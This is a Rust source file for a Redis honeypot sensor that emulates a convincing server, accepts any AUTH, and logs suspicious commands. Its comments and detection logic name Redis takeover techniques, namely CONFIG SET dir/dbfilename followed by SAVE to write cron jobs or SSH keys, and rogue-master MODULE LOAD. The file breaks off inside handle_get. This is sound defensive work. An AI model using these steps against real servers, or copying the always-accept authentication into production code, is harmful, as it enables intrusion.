//! Per-connection Redis session handler: dispatches parsed RESP commands to canned responses,
//! captures credentials and suspicious commands as indicators, and drives the socket I/O loop.
//! See `internal/design/08-remaining-sensors.md`'s "sensor-redis" section for the protocol flow
//! this composes and `resp.rs` for the wire parsing/encoding it drives.
//!
//! Split mirrors sensor-telnet's `handler.rs` and sensor-ssh's `auth.rs`: [`Session::dispatch`]
//! and its per-command handlers are pure functions of `(state, args) -> (reply bytes, events)`
//! with no socket of their own, so they are unit-tested directly below with no live socket.
//! [`handle_connection`] is the only function in this crate that performs socket I/O;
//! it is exercised end-to-end by `tests/integration.rs` instead.
//!
//! **This sensor never actually authenticates or persists anything.** `AUTH` always succeeds (a
//! real unauthenticated Redis instance behaves the same way - the point is to let the attacker
//! proceed and reveal intent, matching sensor-ssh/telnet's own "accept everything" convention).
//! `SET` stores the value in a small per-session map and `GET` reads it back, so the ordinary
//! write-then-read check an attacker's tooling makes (`SET foo bar` / `GET foo`) sees a
//! consistent server; it used to answer nil to every GET, which contradicted the `+OK` two
//! commands earlier. The map is session-scoped and capped (`MAX_KEYS`, `MAX_STORE_BYTES`, and
//! past a small floor the pool every session shares, see `memory.rs`); nothing persists between
//! connections and nothing behind it is real.
//!
//! Beside what the session writes, database 0 holds the made-up portal's cache
//! (`sensor_framework::decoy::cache`), so `KEYS *` finds something, and the commands a takeover
//! runs after `SET` (`SAVE`, `FLUSHALL`, `MODULE LOAD`) are answered and recorded.

use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::ops::Range;
use std::sync::{Arc, LazyLock};
use std::time::Instant;

use tokio::io::{AsyncRead, AsyncReadExt, AsyncWrite, AsyncWriteExt};

use sensor_framework::listener::normalize_dual_stack;
use sensor_framework::returning::{self, Kept};
use sensor_framework::sanitize_value;
use sensor_framework::{
    CaptureMemoryBudget, ConnectionBounds, EventEmitter, Uuid, WanResolver, decoy, persona,
};
use sensor_wire::{
    PROTO_TCP, SIGNAL_HONEYPOT_COMMAND_EXEC, SIGNAL_HONEYPOT_CONNECTION,
    SIGNAL_HONEYPOT_LOGIN_ATTEMPT, SensorEvent, WIRE_VERSION,
};

use crate::memory::{self, Charge};
use crate::resp;

/// This sensor's identity on both the wire `sensor` field and every event's
/// `metadata.protocol_label` - see the design spec's "protocol_label: redis" / "sensor name:
/// redis".
const PROTOCOL_LABEL: &str = "redis";

/// Cap applied to a short attacker-controlled field embedded in metadata (a key name, a CONFIG
/// param, a SLAVEOF host/port token) - matches sensor-ssh's `auth::MAX_METADATA_STRING_LEN` /
/// sensor-telnet's `handler::MAX_USERNAME_LEN` convention.
const MAX_METADATA_STRING_LEN: usize = 255;

/// Cap applied to a longer attacker-controlled value (a SET value, an EVAL script) - matches
/// `sensor_framework::shell::MAX_COMMAND_LEN`'s convention of a generous, fixed bound on a value
/// that isn't just a short identifier.
const MAX_VALUE_LEN: usize = 1024;

/// Size of each individual raw socket read, matching sensor-telnet's `READ_CHUNK_SIZE`
/// convention: deliberately small and fixed, unrelated to `bounds.max_captured_bytes` (which
/// bounds the whole session).
const READ_CHUNK_SIZE: usize = 1024;

/// The `honeypot_connection` event: emitted once, immediately after accept, before any RESP
/// command is read - `authenticated = false` unconditionally, regardless of what an `AUTH` later
/// in the session does.
fn connection_event(
    source_ip: IpAddr,
    wan_ip: Option<IpAddr>,
    session_id: Uuid,
    tls: bool,
) -> SensorEvent {
    let mut metadata = serde_json::json!({ "protocol_label": PROTOCOL_LABEL });
    if tls {
        metadata["tls"] = serde_json::Value::Bool(true);
    }
    SensorEvent {
        v: WIRE_VERSION,
        source_ip,
        wan_ip,
        sensor: PROTOCOL_LABEL.to_string(),
        signal_type: SIGNAL_HONEYPOT_CONNECTION.to_string(),
        protocol: PROTO_TCP.to_string(),
        authenticated: false,
        observed_at: chrono::Utc::now(),
        metadata,
        sample: None,
        session_id: Some(session_id),
        occurrence_id: None,
        reply: None,
    }
}

/// Redis's exact unknown-command error: the ORIGINAL-case command name, then each following
/// argument quoted, e.g. `unknown command 'FoO', with args beginning with: 'a', 'b', `. The old
/// reply uppercased the name and dropped the args clause entirely, which is a one-probe tell. Args
/// are sanitized and length-bounded so an attacker-controlled arg cannot break RESP error framing.
fn unknown_command_error(args: &[&[u8]]) -> String {
    let mut msg = format!(
        "ERR unknown command '{}', with args beginning with: ",
        ledger(args[0], 128)
    );
    for a in args.iter().skip(1).take(20) {
        msg.push('\'');
        msg.push_str(&ledger(a, 128));
        msg.push_str("', ");
    }
    msg
}

/// An argument as display text, for matching a command name and for the ledger. Only the
/// stored value and the key stay bytes; everything written into an event goes through here and
/// then `sanitize_value`.
fn text(arg: &[u8]) -> String {
    String::from_utf8_lossy(arg).into_owned()
}

/// A command or parameter name to match on. No name is anywhere near 64 bytes, so a longer
/// argument only needs to stay unequal to every name; cutting it avoids decoding and casing an
/// attacker-sized argument.
fn name(arg: &[u8]) -> String {
    text(&arg[..arg.len().min(64)])
}

/// Raw bytes [`ledger`] sanitizes at a time. Invalid UTF-8 grows about threefold in `text` and
/// `sanitize_value` keeps several full-length copies, so running it over a 512 KiB argument cost
/// memory out of proportion to the 1 KiB a field keeps; a chunk bounds that to a few tens of KiB.
const LEDGER_CHUNK: usize = 4096;

/// An argument as a sanitized ledger field of at most `max_len` bytes AFTER sanitization.
/// Sanitizing a chunk at a time and stopping once `max_len` sanitized bytes exist keeps the work
/// bounded without letting padding that sanitization removes (CR/LF/tab runs, NULs, zero-width
/// characters) push the payload out of the window: a prefix cut before sanitizing recorded an
/// empty value for a payload behind 4 KiB of such padding. The scan is capped only by the
/// argument's own length, which the parser already bounds.
///
/// Equal to `sanitize_value(text(arg), max_len)` except that NFC composition does not reach across
/// a chunk boundary; [`chunk_end`] and [`skip_csi_tail`] keep a boundary from changing anything
/// else that is kept.
fn ledger(arg: &[u8], max_len: usize) -> String {
    let mut out = String::new();
    let mut start = 0;
    while start < arg.len() && out.len() < max_len {
        let (end, csi_open) = chunk_end(arg, start);
        let mut piece = sanitize_value(&text(&arg[start..end]), usize::MAX);
        // Sanitization collapses a run of line breaks to one space; a run the boundary cut
        // leaves a second space at the start of this piece.
        if start > 0
            && is_line_break(arg[start - 1])
            && is_line_break(arg[start])
            && piece.starts_with(' ')
        {
            piece.remove(0);
        }
        let room = max_len - out.len();
        if piece.len() > room {
            let mut cut = room;
            while !piece.is_char_boundary(cut) {
                cut -= 1;
            }
            out.push_str(&piece[..cut]);
            break;
        }
        out.push_str(&piece);
        start = if csi_open {
            skip_csi_tail(arg, end)
        } else {
            end
        };
    }
    out
}

/// The bytes `sanitize_value` collapses a run of into one space.
fn is_line_break(b: u8) -> bool {
    matches!(b, b'\r' | b'\n' | b'\t' | 0x0B | 0x0C)
}

/// A byte `sanitize_value`'s CSI stripping treats as a parameter: 0x20-0x3F, and the line breaks
/// that have already become a space by then.
fn is_csi_param(b: u8) -> bool {
    (0x20..=0x3F).contains(&b) || is_line_break(b)
}

/// Where the chunk of `arg` starting at `start` ends: at most [`LEDGER_CHUNK`] on and never
/// inside a UTF-8 sequence. A chunk would also end inside an unfinished ANSI CSI escape, which
/// the whole argument strips as one: the end moves back to the escape, or when the escape fills
/// the chunk, the second value is true and the caller continues past the escape with
/// [`skip_csi_tail`]. Always past `start`.
fn chunk_end(arg: &[u8], start: usize) -> (usize, bool) {
    let mut end = (start + LEDGER_CHUNK).min(arg.len());
    if end == arg.len() {
        return (end, false);
    }
    for _ in 0..3 {
        if end > start + 1 && arg[end] & 0xC0 == 0x80 {
            end -= 1;
        }
    }
    if let Some(i) = arg[start..end].iter().rposition(|&b| b == 0x1B) {
        let esc = start + i;
        let open = arg.get(esc + 1) == Some(&b'[')
            && arg[(esc + 2).min(end)..end]
                .iter()
                .all(|&b| is_csi_param(b));
        if open {
            if esc > start {
                return (esc, false);
            }
            return (end, true);
        }
    }
    (end, false)
}

/// The index after the rest of a CSI escape whose parameters ran to `from`: past any more
/// parameter bytes and then one final byte, as `sanitize_value` consumes it.
fn skip_csi_tail(arg: &[u8], mut from: usize) -> usize {
    while let Some(&b) = arg.get(from) {
        if (0x40..=0x7E).contains(&b) {
            return from + 1;
        }
        if !is_csi_param(b) {
            break;
        }
        from += 1;
    }
    from
}

/// A fresh 40-hex id, as Redis mints for `run_id` / `master_replid` on every boot.
fn random_hex40() -> String {
    let bytes: [u8; 20] = rand::random();
    let mut s = String::with_capacity(40);
    for b in bytes {
        s.push_str(&format!("{b:02x}"));
    }
    s
}

// Minted ONCE per process. A real Redis assigns run_id/master_replid a random 40-hex value at
// startup that is then stable for the life of the process; the old canned INFO had no run_id at
// all (and every other value frozen), which a one-line INFO probe flags instantly. Process start
// is captured so uptime advances instead of sitting at a constant 3600.
static RUN_ID: LazyLock<String> = LazyLock::new(random_hex40);
static REPL_ID: LazyLock<String> = LazyLock::new(random_hex40);
static PROCESS_START: LazyLock<Instant> = LazyLock::new(Instant::now);

/// `INFO` reply body: a Redis 7.2.4 standalone master formatted as INFO's real `# Section` /
/// `key:value` layout. The identity/liveness fields that a scanner keys on are dynamic - a
/// per-process `run_id`/`master_replid`, an advancing `uptime`, the real `process_id`, and the OS
/// line sourced from the shared persona - so the reply is not the byte-identical frozen stub the
/// audit flagged. The remaining counters are plausible constants (this trap holds no real data).
fn canned_info() -> String {
    let uptime = PROCESS_START.elapsed().as_secs();
    let uptime_days = uptime / 86_400;
    let pid = std::process::id();
    let now_usec = chrono::Utc::now().timestamp_micros();
    let save_time = chrono::Utc::now().timestamp();
    let os = format!("Linux {} {}", persona::KERNEL_RELEASE, persona::ARCH);
    let run_id = &*RUN_ID;
    let repl_id = &*REPL_ID;
    format!(
        "# Server\r\n\
         redis_version:7.2.4\r\n\
         redis_git_sha1:00000000\r\n\
         redis_git_dirty:0\r\n\
         redis_build_id:a5f6e8c0b3d21947\r\n\
         redis_mode:standalone\r\n\
         os:{os}\r\n\
         arch_bits:64\r\n\
         monotonic_clock:POSIX clock_gettime\r\n\
         multiplexing_api:epoll\r\n\
         atomicvar_api:c11-builtin\r\n\
         process_id:{pid}\r\n\
         process_supervised:no\r\n\
         run_id:{run_id}\r\n\
         tcp_port:6379\r\n\
         server_time_usec:{now_usec}\r\n\
         uptime_in_seconds:{uptime}\r\n\
         uptime_in_days:{uptime_days}\r\n\
         hz:10\r\n\
         configured_hz:10\r\n\
         lru_clock:0\r\n\
         executable:/usr/bin/redis-server\r\n\
         config_file:/etc/redis/redis.conf\r\n\
         io_threads_active:0\r\n\
         \r\n\
         # Clients\r\n\
         connected_clients:1\r\n\
         cluster_connections:0\r\n\
         maxclients:10000\r\n\
         client_recent_max_input_buffer:20480\r\n\
         client_recent_max_output_buffer:0\r\n\
         blocked_clients:0\r\n\
         tracking_clients:0\r\n\
         pubsub_clients:0\r\n\
         watching_clients:0\r\n\
         clients_in_timeout_table:0\r\n\
         total_blocking_keys:0\r\n\
         \r\n\
         # Memory\r\n\
         used_memory:1048576\r\n\
         used_memory_human:1.00M\r\n\
         used_memory_rss:12582912\r\n\
         used_memory_rss_human:12.00M\r\n\
         used_memory_peak:1150976\r\n\
         used_memory_peak_human:1.10M\r\n\
         used_memory_lua:0\r\n\
         used_memory_scripts:0\r\n\
         number_of_cached_scripts:0\r\n\
         maxmemory:268435456\r\n\
         maxmemory_human:256.00M\r\n\
         maxmemory_policy:noeviction\r\n\
         mem_fragmentation_ratio:12.00\r\n\
         mem_allocator:jemalloc-5.3.0\r\n\
         \r\n\
         # Persistence\r\n\
         loading:0\r\n\
         async_loading:0\r\n\
         rdb_changes_since_last_save:0\r\n\
         rdb_bgsave_in_progress:0\r\n\
         rdb_last_save_time:{save_time}\r\n\
         rdb_last_bgsave_status:ok\r\n\
         aof_enabled:0\r\n\
         aof_last_bgrewrite_status:ok\r\n\
         aof_last_write_status:ok\r\n\
         \r\n\
         # Stats\r\n\
         total_connections_received:1\r\n\
         total_commands_processed:1\r\n\
         instantaneous_ops_per_sec:0\r\n\
         total_net_input_bytes:31\r\n\
         total_net_output_bytes:0\r\n\
         rejected_connections:0\r\n\
         sync_full:0\r\n\
         expired_keys:0\r\n\
         evicted_keys:0\r\n\
         keyspace_hits:0\r\n\
         keyspace_misses:0\r\n\
         pubsub_channels:0\r\n\
         pubsub_patterns:0\r\n\
         latest_fork_usec:0\r\n\
         total_forks:0\r\n\
         \r\n\
         # Replication\r\n\
         role:master\r\n\
         connected_slaves:0\r\n\
         master_failover_state:no-failover\r\n\
         master_replid:{repl_id}\r\n\
         master_replid2:0000000000000000000000000000000000000000\r\n\
         master_repl_offset:0\r\n\
         second_repl_offset:-1\r\n\
         repl_backlog_active:0\r\n\
         repl_backlog_size:1048576\r\n\
         \r\n\
         # CPU\r\n\
         used_cpu_sys:0.100000\r\n\
         used_cpu_user:0.080000\r\n\
         used_cpu_sys_children:0.000000\r\n\
         used_cpu_user_children:0.000000\r\n\
         \r\n\
         # Cluster\r\n\
         cluster_enabled:0\r\n\
         \r\n\
         # Keyspace\r\n\
         db0:keys=6,expires=0,avg_ttl=0\r\n"
    )
}

/// Canned `CONFIG GET *` reply: a small, plausible flat key/value array (real Redis returns
/// alternating parameter-name/value bulk strings for a `CONFIG GET` match).
fn canned_config_get() -> Vec<u8> {
    resp::array_of_bulk_strings(&[
        "maxmemory",
        "268435456",
        "maxmemory-policy",
        "noeviction",
        "save",
        "3600 1 300 100 60 10000",
        "appendonly",
        "no",
    ])
}

/// Per-connection RESP session state: just enough to track whether this connection has issued a
/// (always-accepted) `AUTH` yet, and the connection attributes every emitted event carries. See
/// the module doc for why there is no real credential or key/value store behind any of this.
pub struct Session {
    source_ip: IpAddr,
    wan_ip: Option<IpAddr>,
    session_id: Uuid,
    authenticated: bool,
    /// Values SET this session, read back by GET, stored whole. Bounded by `MAX_KEYS` entries
    /// and `MAX_STORE_BYTES` in total, and past `memory::STORE_FLOOR` by the pool every session
    /// shares, so the sessions together cannot grow the process past its memory limit.
    keys: HashMap<Vec<u8>, Vec<u8>>,
    /// Bytes of keys and values currently held, against `MAX_STORE_BYTES`.
    store_bytes: usize,
    /// The store's charge to the shared pool.
    store_memory: Charge,
    /// The portal's cache, until this session deletes or replaces a key of it. Built when first
    /// asked for: most sessions never look.
    decoy: Option<Vec<(String, String)>>,
    /// A key was set or deleted, so the next session of this address starts from this one.
    changed: bool,
    /// The database `SELECT` chose.
    database: u8,
    /// Connection arrived over TLS; stamped on every event as `"tls": true`.
    tls: bool,
}

/// What a session leaves for the next one of its address ([`sensor_framework::returning`]).
#[derive(Clone)]
struct Left {
    keys: HashMap<Vec<u8>, Vec<u8>>,
    decoy: Option<Vec<(String, String)>>,
}

static LEFT: Kept<Left> = Kept::new(256);
/// A session holding more than this leaves nothing.
const MAX_LEFT_BYTES: usize = 64 * 1024;

/// Bytes of keys and values.
fn held(keys: &HashMap<Vec<u8>, Vec<u8>>) -> usize {
    keys.iter().map(|(k, v)| k.len() + v.len()).sum()
}

impl Drop for Session {
    fn drop(&mut self) {
        if self.changed && self.store_bytes <= MAX_LEFT_BYTES {
            let left = Left {
                keys: std::mem::take(&mut self.keys),
                decoy: self.decoy.take(),
            };
            let at = LEFT.put(self.source_ip, &left);
            let mut all = left.decoy.unwrap_or_else(|| decoy::cache(self.source_ip));
            // Keys and values are bytes; those that are not text stay here.
            all.extend(left.keys.into_iter().filter_map(|(key, value)| {
                Some((String::from_utf8(key).ok()?, String::from_utf8(value).ok()?))
            }));
            all.sort();
            returning::share_redis(self.source_ip, &all, at);
        }
    }
}

/// Distinct keys, and total key+value bytes, one session may hold. A SET that would exceed
/// either, or that the shared pool cannot hold, is refused with the error a real instance gives
/// when it is out of memory under its `noeviction` policy; acknowledging the write and then
/// dropping or cutting it was the same contradiction as the old always-nil GET, just moved to
/// the limit.
const MAX_KEYS: usize = 256;
const MAX_STORE_BYTES: usize = 1024 * 1024;
const OOM_REPLY: &str = "OOM command not allowed when used memory > 'maxmemory'.";

impl Session {
    /// `source_ip`/`wan_ip` are this connection's real attributes; every event this type ever
    /// emits carries them verbatim, matching sensor-ssh's `AuthState::new` convention. The store
    /// draws on `pool` past its floor.
    pub fn new(
        source_ip: IpAddr,
        wan_ip: Option<IpAddr>,
        session_id: Uuid,
        pool: &CaptureMemoryBudget,
    ) -> Self {
        // What this address's last session left, if the pool has room for it.
        let mut store_memory = Charge::new(pool, memory::STORE_FLOOR);
        let (mut keys, mut decoy, mut store_bytes) = (HashMap::new(), None, 0);
        let own = LEFT.dated(source_ip);
        let left = match returning::shared_redis(source_ip, own.as_ref().map(|o| o.0)) {
            // Another sensor's, and later: all of it stands in for the decoy's keys.
            Some(all) => Some(Left {
                keys: HashMap::new(),
                decoy: Some(all),
            }),
            None => own.map(|o| o.1),
        };
        if let Some(left) = left {
            let bytes = held(&left.keys);
            if store_memory.set(bytes + left.keys.len() * memory::ENTRY_OVERHEAD) {
                (keys, decoy, store_bytes) = (left.keys, left.decoy, bytes);
            }
        }
        Self {
            source_ip,
            wan_ip,
            session_id,
            authenticated: false,
            keys,
            store_bytes,
            store_memory,
            decoy,
            changed: false,
            database: 0,
            tls: false,
        }
    }

    /// Mark every event this session emits as having arrived over TLS.
    pub fn with_tls(mut self, tls: bool) -> Self {
        self.tls = tls;
        self
    }

    pub fn is_authenticated(&self) -> bool {
        self.authenticated
    }

    /// Build one event carrying this session's connection attributes. `authenticated` is passed
    /// explicitly rather than always reading `self.authenticated`: `AUTH`'s own login-attempt
    /// event must be `true` (the fact just happened, regardless of what `self.authenticated` was
    /// a moment ago), while every other event mirrors the session's current state, matching the
    /// wire contract's signal-type mapping table ("Command captured -> authenticated: true (or
    /// false if no auth)").
    fn build_event(
        &self,
        signal_type: &str,
        authenticated: bool,
        mut metadata: serde_json::Value,
    ) -> SensorEvent {
        if self.tls {
            metadata["tls"] = serde_json::Value::Bool(true);
        }
        SensorEvent {
            v: WIRE_VERSION,
            source_ip: self.source_ip,
            wan_ip: self.wan_ip,
            sensor: PROTOCOL_LABEL.to_string(),
            signal_type: signal_type.to_string(),
            protocol: PROTO_TCP.to_string(),
            authenticated,
            observed_at: chrono::Utc::now(),
            metadata,
            sample: None,
            session_id: Some(self.session_id),
            occurrence_id: None,
            reply: None,
        }
    }

    /// Dispatch one already-parsed, non-empty command to its handler, returning the raw RESP
    /// reply bytes to write back to the socket and any events to emit. The command name is
    /// matched case-insensitively (real Redis clients send both `PING` and `ping`). Panics if
    /// `args` is empty - the only caller, `RespReader::read_command`'s loop, already filters
    /// empty parses out before returning `ReadOutcome::Command`. The arguments are borrowed: the
    /// read loop passes slices of its own buffer, so a command is never copied to be dispatched.
    pub fn dispatch<A: AsRef<[u8]>>(&mut self, args: &[A]) -> (Vec<u8>, Vec<SensorEvent>) {
        let args: Vec<&[u8]> = args.iter().map(AsRef::as_ref).collect();
        let args = args.as_slice();
        let cmd = name(args[0]).to_ascii_uppercase();
        match cmd.as_str() {
            // Real Redis PING echoes its optional message (as a bulk string) and errors on excess
            // arity; a bare PING is +PONG.
            "PING" => match args.len() {
                1 => (resp::simple_string("PONG"), vec![]),
                2 => (resp::bulk_bytes(args[1]), vec![]),
                _ => (
                    resp::error_reply("ERR wrong number of arguments for 'ping' command"),
                    vec![],
                ),
            },
            "AUTH" => self.handle_auth(args),
            "INFO" => (resp::bulk_string(&canned_info()), vec![]),
            "CONFIG" => self.handle_config(args),
            "SET" => self.handle_set(args),
            "GET" => self.handle_get(args),
            "SLAVEOF" | "REPLICAOF" => self.handle_replicaof(&cmd, args),
            "EVAL" | "SCRIPT" => self.handle_eval(&cmd, args),
            "KEYS" | "SCAN" | "DBSIZE" | "EXISTS" | "TYPE" | "TTL" | "STRLEN" | "ECHO"
            | "SELECT" | "CLIENT" | "COMMAND" | "LASTSAVE" | "TIME" | "QUIT" => {
                (self.look(&cmd, args), vec![])
            }
            "SAVE" | "BGSAVE" | "BGREWRITEAOF" | "FLUSHALL" | "FLUSHDB" | "DEL" | "UNLINK"
            | "MODULE" => self.handle_change(&cmd, args),
            _ => (resp::error_reply(&unknown_command_error(args)), vec![]),
        }
    }

    fn decoy(&mut self) -> &mut Vec<(String, String)> {
        let reader = self.source_ip;
        self.decoy.get_or_insert_with(|| decoy::cache(reader))
    }

    /// Every key a client sees: the portal's in database 0, and this session's own.
    fn key_names(&mut self) -> Vec<Vec<u8>> {
        let mut names: Vec<Vec<u8>> = self.keys.keys().cloned().collect();
        if self.database == 0 {
            names.extend(self.decoy().iter().map(|(k, _)| k.clone().into_bytes()));
        }
        names
    }

    /// The portal value under `key`, if this session has not covered or deleted it.
    fn decoy_value(&mut self, key: &[u8]) -> Option<String> {
        if self.database != 0 {
            return None;
        }
        self.decoy()
            .iter()
            .find(|(k, _)| k.as_bytes() == key)
            .map(|(_, v)| v.clone())
    }

    /// Commands that only look: no event, like GET of a key the session set.
    fn look(&mut self, cmd: &str, args: &[&[u8]]) -> Vec<u8> {
        let wrong_arity = || {
            resp::error_reply(&format!(
                "ERR wrong number of arguments for '{}' command",
                cmd.to_ascii_lowercase()
            ))
        };
        let needs = match cmd {
            "KEYS" | "TYPE" | "TTL" | "STRLEN" | "ECHO" | "SELECT" | "SCAN" | "EXISTS" => 2,
            _ => 1,
        };
        if args.len() < needs
            || (args.len() > needs && !matches!(cmd, "SCAN" | "EXISTS" | "CLIENT" | "COMMAND"))
        {
            return wrong_arity();
        }
        let length = |s: &mut Self, key: &[u8]| {
            s.keys
                .get(key)
                .map(Vec::len)
                .or_else(|| s.decoy_value(key).map(|v| v.len()))
        };
        match cmd {
            "KEYS" => array(self.key_names().iter().filter(|k| glob(k, args[1]))),
            "SCAN" => {
                let pattern = args
                    .iter()
                    .position(|a| a.eq_ignore_ascii_case(b"match"))
                    .and_then(|i| args.get(i + 1))
                    .copied()
                    .unwrap_or(b"*");
                // Everything in one pass; cursor 0 says the scan is over.
                let mut out = b"*2\r\n$1\r\n0\r\n".to_vec();
                out.extend(array(self.key_names().iter().filter(|k| glob(k, pattern))));
                out
            }
            "DBSIZE" => integer(self.key_names().len() as i64),
            "EXISTS" => {
                let n = args[1..]
                    .iter()
                    .filter(|k| length(self, k).is_some())
                    .count();
                integer(n as i64)
            }
            "TYPE" => resp::simple_string(if length(self, args[1]).is_some() {
                "string"
            } else {
                "none"
            }),
            "TTL" => integer(if length(self, args[1]).is_some() {
                -1
            } else {
                -2
            }),
            "STRLEN" => integer(length(self, args[1]).unwrap_or(0) as i64),
            "ECHO" => resp::bulk_bytes(args[1]),
            "SELECT" => match std::str::from_utf8(args[1])
                .ok()
                .and_then(|n| n.parse().ok())
            {
                Some(n @ 0..=15u8) => {
                    self.database = n;
                    resp::simple_string("OK")
                }
                _ => resp::error_reply("ERR DB index is out of range"),
            },
            "CLIENT" => match args.get(1).map(|a| name(a).to_ascii_uppercase()).as_deref() {
                Some("GETNAME") => resp::nil_bulk_string(),
                Some("ID") => integer(118),
                _ => resp::simple_string("OK"),
            },
            "COMMAND" => b"*0\r\n".to_vec(),
            "LASTSAVE" => integer(chrono::Utc::now().timestamp() - 1_207),
            "TIME" => {
                let now = chrono::Utc::now();
                resp::array_of_bulk_strings(&[
                    &now.timestamp().to_string(),
                    &now.timestamp_subsec_micros().to_string(),
                ])
            }
            _ => resp::simple_string("OK"),
        }
    }

    /// Commands that would change the server or its disk. Each is recorded: `SAVE` after a
    /// `CONFIG SET dir` is the step that writes a cron job or an SSH key.
    fn handle_change(&mut self, cmd: &str, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        let captured: Vec<String> = args[1..]
            .iter()
            .take(MAX_KEYS)
            .map(|a| ledger(a, MAX_METADATA_STRING_LEN))
            .collect();
        let event = self.build_event(
            SIGNAL_HONEYPOT_COMMAND_EXEC,
            self.authenticated,
            serde_json::json!({
                "protocol_label": PROTOCOL_LABEL,
                "command": cmd,
                "args": captured,
            }),
        );
        let reply = match cmd {
            "SAVE" => resp::simple_string("OK"),
            "BGSAVE" => resp::simple_string("Background saving started"),
            "BGREWRITEAOF" => resp::simple_string("Background append only file rewriting started"),
            "FLUSHALL" | "FLUSHDB" => {
                self.changed = true;
                self.keys.clear();
                self.store_bytes = 0;
                self.store_memory.set(0);
                if cmd == "FLUSHALL" || self.database == 0 {
                    self.decoy = Some(Vec::new());
                }
                resp::simple_string("OK")
            }
            "DEL" | "UNLINK" => {
                if args.len() < 2 {
                    return (
                        resp::error_reply(&format!(
                            "ERR wrong number of arguments for '{}' command",
                            cmd.to_ascii_lowercase()
                        )),
                        vec![],
                    );
                }
                let mut gone = 0;
                for key in &args[1..] {
                    if let Some(value) = self.keys.remove(*key) {
                        self.store_bytes -= key.len() + value.len();
                        gone += 1;
                    } else if self.decoy_value(key).is_some() {
                        self.decoy().retain(|(k, _)| k.as_bytes() != *key);
                        gone += 1;
                    }
                }
                self.changed |= gone > 0;
                self.store_memory
                    .set(self.store_bytes + self.keys.len() * memory::ENTRY_OVERHEAD);
                integer(gone)
            }
            // The rogue-master route: the module never arrived, so it cannot load.
            _ => match args.get(1).map(|a| name(a).to_ascii_uppercase()).as_deref() {
                Some("LIST") => return (b"*0\r\n".to_vec(), vec![]),
                _ => resp::error_reply(
                    "ERR Error loading the extension. Please check the server logs.",
                ),
            },
        };
        (reply, vec![event])
    }

    /// `AUTH <password>` or the Redis 6+ ACL form `AUTH <username> <password>`. Every offered
    /// credential is accepted - see the module doc for why. The password is compared once with the
    /// canaries this deployment planted (`sensor_framework::canary`); neither argument is ever placed
    /// in `metadata` or anywhere else: they live only in this call's local `args` slice, owned by
    /// the read loop's per-command buffer, and are dropped when this function returns. Mirrors
    /// sensor-telnet's `_password` / sensor-ssh's `_password` local-binding convention.
    fn handle_auth(&mut self, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        if args.len() != 2 && args.len() != 3 {
            return (
                resp::error_reply("ERR wrong number of arguments for 'auth' command"),
                vec![],
            );
        }
        self.authenticated = true;
        let mut event = self.build_event(
            SIGNAL_HONEYPOT_LOGIN_ATTEMPT,
            true,
            serde_json::json!({ "protocol_label": PROTOCOL_LABEL }),
        );
        if let Some(password) = args.last() {
            sensor_framework::canary::note(&mut event, password);
        }
        (resp::simple_string("OK"), vec![event])
    }

    /// `CONFIG GET ...` / `CONFIG SET ...`. Only these two subcommands are emulated, matching the
    /// design spec's enumerated command set; anything else is refused like a real unrecognized
    /// subcommand would be.
    fn handle_config(&mut self, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        let Some(sub) = args.get(1) else {
            return (
                resp::error_reply("ERR wrong number of arguments for 'config' command"),
                vec![],
            );
        };
        match name(sub).to_ascii_uppercase().as_str() {
            "GET" => (canned_config_get(), vec![]),
            "SET" => self.handle_config_set(args),
            other => (
                resp::error_reply(&format!("ERR Unknown CONFIG subcommand '{other}'")),
                vec![],
            ),
        }
    }

    /// `CONFIG SET <param> <value>`. Always replies `+OK` (this sensor has no real config to
    /// mutate), but only `dir`/`dbfilename` emit an indicator event: those two are the classic
    /// Redis RCE staging primitive (point the RDB save directory and filename at a web root, then
    /// `SET` a payload and `SAVE`) - see the design spec's "log as indicator (filesystem write
    /// attempt)". Any other param is accepted silently, matching real Redis's own breadth of
    /// harmless `CONFIG SET` targets.
    fn handle_config_set(&mut self, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        if args.len() < 4 {
            return (
                resp::error_reply("ERR wrong number of arguments for 'config|set' command"),
                vec![],
            );
        }
        let param_lower = name(args[2]).to_ascii_lowercase();
        let mut events = Vec::new();
        if param_lower == "dir" || param_lower == "dbfilename" {
            let param = ledger(args[2], MAX_METADATA_STRING_LEN);
            let value = ledger(args[3], MAX_VALUE_LEN);
            events.push(self.build_event(
                SIGNAL_HONEYPOT_COMMAND_EXEC,
                self.authenticated,
                serde_json::json!({
                    "protocol_label": PROTOCOL_LABEL,
                    "command": "CONFIG SET",
                    "param": param,
                    "value": value,
                }),
            ));
        }
        (resp::simple_string("OK"), events)
    }

    /// `SET <key> <value>`: stored for this session (see the module doc); the key and value are
    /// captured as indicators, sanitized through `sanitize_value` before they can reach the
    /// event record.
    fn handle_set(&mut self, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
        if args.len() < 3 {
            return (
                resp::error_reply("ERR wrong number of arguments for 'set' command"),
                vec![],
            );
        }
        let key = ledger(args[1], MAX_METADATA_STRING_LEN);
        let value = ledger(args[2], MAX_VALUE_LEN);
        let event = self.build_event(
            SIGNAL_HONEYPOT_COMMAND_EXEC,
            self.authenticated,
            serde_json::json!({
                "protocol_label": PROTOCOL_LABEL,
                "command": "SET",
                "key": key,
                "value": value,
            }),
        );
        // Keep the raw value whole so GET hands back exactly what was SET; the sanitized copy
        // above is for the ledger only. A write the store cannot hold is refused, never cut or
        // silently dropped behind an +OK. The attempt is still evidence, so the event stands.
        let previous = self
            .keys
            .get(args[1])
            .map_or(0, |v| args[1].len() + v.len());
        let incoming = args[1].len() + args[2].len();
        let new_key = !self.keys.contains_key(args[1]);
        let after = self.store_bytes - previous + incoming;
        let keys_after = self.keys.len() + usize::from(new_key);
        if keys_after > MAX_KEYS
            || after > MAX_STORE_BYTES
            || !self
                .store_memory
                .set(after + keys_after * memory::ENTRY_OVERHEAD)
        {
            return (resp::error_reply(OOM_REPLY), vec![event]);
        }
        if self.decoy_value(args[1]).is_some() {
            self.decoy().retain(|(k, _)| k.as_bytes() != args[1]);
        }
        self.keys.insert(args[1].to_vec(), args[2].to_vec());
        self.store_bytes = after;
        self.changed = true;
        (resp::simple_string("OK"), vec![event])
    }

    /// `GET <key>`: the value SET earlier this session, else the portal's, else nil. Only a read of
    /// the portal's data is an event.
    fn handle_get(&mut self, args: &[&[u8]]) -> (Vec<u8>, Vec<SensorEvent>) {
